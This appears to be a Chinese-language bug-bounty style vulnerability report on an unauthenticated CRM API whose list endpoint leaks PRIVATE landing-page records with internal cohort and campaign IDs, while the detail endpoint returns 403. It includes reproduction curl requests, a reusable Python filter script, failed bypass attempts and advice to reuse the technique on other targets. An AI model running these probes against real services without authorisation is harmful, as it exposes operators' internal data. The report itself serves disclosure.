# KStore CRM landing-pages 列表 vs 详情：同一 PRIVATE 对象的授权判定不一致

## 一、一句话结论

`GET /v1/stores/{storeSlug}/landing-pages`（列表）**不做可见性过滤、不做授权判定**，零凭据即返回全量活动记录，
其中包含 `visibility:"PRIVATE"` 的定向投放活动（`pageType:"COHORT_LANDING_PAGE"`），明文带出内部
`cohortIDs`（24 位 Mongo ObjectId 形态）、`campaignID`、`variants → 商品` 映射、S3 banner 路径与 `createdAt`。

而**同一个对象**的详情路由 `GET /v1/stores/{storeSlug}/landing-pages/{pageSlug}` 及其 `/products` 子路由，
对匿名调用者返回 `403 FORBIDDEN {"error":"Action not allowed"}`。

⇒ 列表与详情对同一私有对象的授权基准不一致：服务端在详情侧判定「该对象不可读」，
却在列表侧把它连同内部标识一起交出。属访问控制缺失（IDOR / broken object-level access control），
不在参数没带对上。

## 二、前置条件

1. 无需账号、Cookie、Authorization / Bearer。
2. 仅需普通浏览器 UA（可选 `Accept: application/json`）。
3. **必须直连或 `--noproxy '*'`**：本机默认代理会静默改写响应（python 用 `ProxyHandler({})` / `trust_env=False`）。
4. `{storeSlug}` 为 slug 形式（`GET /v1/stores/store-map` 可查），数字 storeId 会 404。

## 三、复现四步（真实请求 / 真实回显）

```bash
B=https://<crm-backend-host>      # 例：prod-platform-<brand>-crm.<主域>
S=<store-slug>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
```

### 步骤 0 —— 分页限制自证（证明默认只给了一页）

```http
GET /v1/stores/{storeSlug}/landing-pages HTTP/1.1
Host: <crm-backend-host>
User-Agent: <Chrome/131>
Accept: application/json
```

```
HTTP/1.1 200 OK
Content-Length: 27681
{"storeLandingPages":[... 15 条 ...],
 "paginationInfo":{"hasMore":true,"nextCursor":"2026-08-06T09:44:03Z__<id>"}}
```

判据：15 条 + `hasMore:true` + 给了 `nextCursor` ⇒ 还有未返回的页，**不要**把 15 条当成"就这么多"。

### 步骤 1 —— 主判据：limit 顶掉分页，取全量并筛 PRIVATE

```http
GET /v1/stores/{storeSlug}/landing-pages?limit=100 HTTP/1.1
Host: <crm-backend-host>
User-Agent: <Chrome/131>
Accept: application/json
```

```
HTTP/1.1 200 OK
Content-Length: 41062
{"storeLandingPages":[{"slug":"test-cohort",
   "visibility":"PRIVATE",
   "pageType":"COHORT_LANDING_PAGE",
   "cohortIDs":["69ff258abf5050bd2ba3520a"],
   "campaignID":"CMP-dd10b55b-7b6c-4980",
   "pageTitle":"Test Cohort",
   "pageSubtitle":"Test Landing Cohort",
   "variants":{"VAR-67617f4b-b8dd-4e99":1,"VAR-e36fded6-822b-4c3e":2},
   "bannerWebImageURL":"https://<s3-bucket>.s3.<region>.amazonaws.com/assets/.../banner.jpg",
   "content":"", "isActive":true, "createdAt":"2026-05-09T13:48:06.457Z"}, ...],
 "paginationInfo":{"hasMore":false,"nextCursor":""}}
```

15 → 34 条，`hasMore` 转 false。私有活动连同内部 cohort / campaign 标识一次性全出。

筛选用一行脚本（换目标时直接复用）：

```bash
curl -sS --noproxy '*' -H 'Accept: application/json' \
  "$B/v1/stores/$S/landing-pages?limit=100" -o all.json
python3 - <<'PY'
import json
d = json.load(open('all.json'))
pages = d['storeLandingPages']
print('total', len(pages), 'pagination', d.get('paginationInfo'))
for p in pages:
    if p.get('visibility') != 'PUBLIC':
        print({k: p.get(k) for k in
               ('slug','visibility','pageType','cohortIDs','campaignID',
                'pageTitle','variants','isActive','createdAt')})
PY
```

### 步骤 2 —— 反证：同一对象详情被服务端自己拒绝

```http
GET /v1/stores/{storeSlug}/landing-pages/test-cohort HTTP/1.1
Host: <crm-backend-host>
```

```
HTTP/1.1 403 Forbidden
Content-Length: 103
{"error":"Action not allowed","errCode":"FORBIDDEN","requestId":"18d17e76-27c9-4cde-8ee8-dc74590475cf"}
```

服务端对匿名调用者明确判定「该对象不可读」，但步骤 1 的列表已经把它完整交出 —— 这就是冲突点。

### 步骤 3 —— 对照：拦截是按页名单，不是按 visibility 属性

```http
GET /v1/stores/{storeSlug}/landing-pages/test-cohort/products?limit=200   → 403 / 103B（同上）
```

同一 store 下**另一个** `visibility:"PRIVATE"` 的页 `test-physical`：

```http
GET /v1/stores/{storeSlug}/landing-pages/test-physical                   → 200 / 651B
GET /v1/stores/{storeSlug}/landing-pages/test-physical/products?limit=200 → 200 / 13856B
```

若拦截是按 `visibility` 属性统一做的，`test-physical` 也应 403；实际 200 ⇒ 详情侧存在**逐页授权名单**，
而列表侧完全没有对应判定。

## 四、判据（三条同时成立才算）

| 观测 | 含义 |
|---|---|
| 零凭据列表 200，响应内出现 `visibility:"PRIVATE"` 的对象 | 列表未按可见性过滤（核心条件 a） |
| 该对象带 `cohortIDs` / `campaignID` / `pageType:"COHORT_LANDING_PAGE"` / `variants` | 内部定向投放标识被非预期读取（核心条件 b） |
| 同一对象详情或 `/products` 子路由对匿名返 `403 FORBIDDEN` | 服务端自认不可读，证明列表侧缺失判定（核心条件 c） |
| 另一 PRIVATE 页详情返 200 | 拦截为逐页名单而非属性级 ⇒ 佐证两侧判定独立 |
| 默认分页 `hasMore:true` + `nextCursor` | 不能用默认页下结论，必须 `limit` 或翻页 |

## 五、影响边界（诚实标注，别夸大）

- 泄露内容为**活动元数据**：内部 cohortID（24 位 ObjectId）、内部 campaignID、S3 banner 路径、
  `variants → 商品` 映射、`createdAt`、`isActive`。
- **不含**用户 PII、**不含**券码/兑换码、**不含**凭据。
- 该私有页的 `content` 字段为空串，故未泄露活动正文。
- cohortID 能否被客户端用于伪造 cohort 归属、进而领取定向折扣价 —— **未验证**。
  实测同类"专属折扣"活动的目录价与公开页逐项同价（250=250、500=500、1000=1000），
  折扣不在商品价目层，故本条**不宣称**可换取定向低价。
- 因此本条定级 low：是真实的授权判定不一致与信息泄露，但不是直接的获卡/资金路径。

## 六、已证否的绕过（11 种，别再重复试）

对 `test-cohort` 详情尝试下列全部 → 均 `403 / 103B`：

`includeInactive=true` · `visibility=PRIVATE` · `preview=true` · `draft=true` · `admin=true` ·
`cohortID=<真实值>` · `storeId` 头 · `UserID` 头 · `X-KGEN-Signature + X-Client-Id + X-Client-Secret + req-path` 组合

尾斜杠变体 → `19B / 404`。

结论：不是参数没带对，详情侧就是有独立授权判定；**价值在列表侧**，不要试图打通详情。

## 七、失败时的常见原因

1. **走了平台代理** → 响应被改写或命中缓存，出现"体积对不上 / 内容缺字段"。必须 `curl --noproxy '*'`
   或 `urllib.request.build_opener(ProxyHandler({}))` / `requests trust_env=False`。
2. **只用默认分页** → 只见 15 条，误判"没有 PRIVATE 页"。必须 `?limit=100`（或跟 `nextCursor`）。
   实测该接口可被 `limit` 顶到全量，说明分页只在前端生效/服务端上限宽松，值得在同类目标上作为固定动作。
3. **storeId 写成数字 id** → 404；必须先 `GET /v1/stores/store-map` 取 slug。
4. **打的是主站前端域名**而不是 CRM 后端域名 → Next.js SPA 兜底 200 HTML，看不到 JSON。
5. **把详情 403 当成"整站无漏洞"** → 本条漏洞面在列表侧，详情 403 恰是反证材料，必须两者都测。
6. 响应已无 `visibility` 字段或 PRIVATE 条目消失 → 厂商已修，本条不成立。